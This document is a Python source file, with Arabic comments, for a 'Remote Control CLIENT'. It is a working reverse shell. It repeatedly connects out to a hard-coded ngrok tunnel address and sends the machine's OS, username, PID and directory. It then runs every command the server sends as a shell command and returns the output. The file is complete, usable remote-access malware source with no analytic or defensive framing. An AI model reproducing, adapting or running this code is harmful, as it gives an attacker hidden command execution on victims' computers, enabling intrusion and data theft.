#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════╗
║         Remote Control CLIENT - Python               ║
║   Libraries: socket, subprocess, os, sys             ║
╚══════════════════════════════════════════════════════╝
"""

import socket
import subprocess
import os
import sys

# ──────────────────────────────────────────────
#  إعدادات الاتصال - Connection Settings
# ──────────────────────────────────────────────
SERVER_HOST = "6.tcp.eu.ngrok.io"   # ← عنوان السيرفر (غيّره لعنوان IP الحقيقي)
SERVER_PORT = 15483          # ← نفس البورت اللي السيرفر شغال عليه
BUFFER_SIZE = 4096
ENCODING    = "utf-8"


def connect_to_server() -> socket.socket:
    """ينشئ اتصال TCP بالسيرفر مع إعادة المحاولة."""
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((SERVER_HOST, SERVER_PORT))
            print(f"[+] Connected to {SERVER_HOST}:{SERVER_PORT}")
            return s
        except (ConnectionRefusedError, OSError) as e:
            print(f"[-] Connection failed: {e}  — retrying in 5s …")
            import time; time.sleep(5)


def recv_all(sock: socket.socket) -> str:
    """يستقبل البيانات حتى يخلص."""
    data = b""
    sock.settimeout(0.5)
    try:
        while True:
            chunk = sock.recv(BUFFER_SIZE)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    sock.settimeout(None)
    return data.decode(ENCODING, errors="replace")


def send_msg(sock: socket.socket, msg: str):
    """يبعت رسالة للسيرفر."""
    sock.sendall(msg.encode(ENCODING))


def execute_command(command: str) -> str:
    """ينفّذ أمر shell ويرجع الناتج."""
    command = command.strip()

    # ── أوامر خاصة ──
    if command.lower().startswith("cd "):
        path = command[3:].strip()
        try:
            os.chdir(path)
            return f"[*] Changed directory to: {os.getcwd()}"
        except FileNotFoundError:
            return f"[-] Directory not found: {path}"
        except PermissionError:
            return f"[-] Permission denied: {path}"

    if command.lower() == "pwd":
        return os.getcwd()

    if command.lower() == "sysinfo":
        info = (
            f"OS      : {sys.platform}\n"
            f"Python  : {sys.version.split()[0]}\n"
            f"CWD     : {os.getcwd()}\n"
            f"PID     : {os.getpid()}\n"
            f"User    : {os.environ.get('USER', os.environ.get('USERNAME', 'unknown'))}"
        )
        return info

    # ── تنفيذ الأوامر العادية ──
    try:
        result = subprocess.run(
            command,
            shell=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            timeout=30,
            cwd=os.getcwd()
        )
        output  = result.stdout.decode(ENCODING, errors="replace")
        err_out = result.stderr.decode(ENCODING, errors="replace")

        response = output
        if err_out:
            response += f"\n[STDERR]: {err_out}"
        if not response.strip():
            response = "[*] Command executed (no output)"
        return response

    except subprocess.TimeoutExpired:
        return "[-] Command timed out (30s)"
    except Exception as e:
        return f"[-] Execution error: {e}"


def run_client():
    """الحلقة الرئيسية للكلاينت."""
    sock = connect_to_server()

    # ──── إرسال معلومات الجهاز عند الاتصال ────
    hello = (
        f"[+] CLIENT CONNECTED\n"
        f"    OS   : {sys.platform}\n"
        f"    CWD  : {os.getcwd()}\n"
        f"    User : {os.environ.get('USER', os.environ.get('USERNAME', 'unknown'))}\n"
        f"    PID  : {os.getpid()}"
    )
    send_msg(sock, hello)

    try:
        while True:
            # ── استقبل الأمر ──
            try:
                raw = sock.recv(BUFFER_SIZE)
                if not raw:
                    print("[-] Server closed connection.")
                    break
                command = raw.decode(ENCODING, errors="replace").strip()
            except (ConnectionResetError, OSError):
                print("[-] Lost connection to server.")
                break

            print(f"[>] Received command: {command!r}")

            # ── أمر الإنهاء ──
            if command.lower() in ("exit", "quit", "bye"):
                send_msg(sock, "[*] Client disconnecting. Goodbye!")
                break

            # ── نفّذ وابعت الناتج ──
            output = execute_command(command)
            prompt = f"\n[{os.getcwd()}] $ "
            send_msg(sock, output + prompt)

    except KeyboardInterrupt:
        print("\n[!] Interrupted by user.")
    finally:
        sock.close()
        print("[*] Socket closed.")


# ──────────────────────────────────────────────
if __name__ == "__main__":
    # يمكن تمرير عنوان السيرفر والبورت كـ arguments
    if len(sys.argv) >= 2:
        SERVER_HOST = sys.argv[1]
    if len(sys.argv) >= 3:
        SERVER_PORT = int(sys.argv[2])

    print(f"[*] Starting client → {SERVER_HOST}:{SERVER_PORT}")
    run_client()
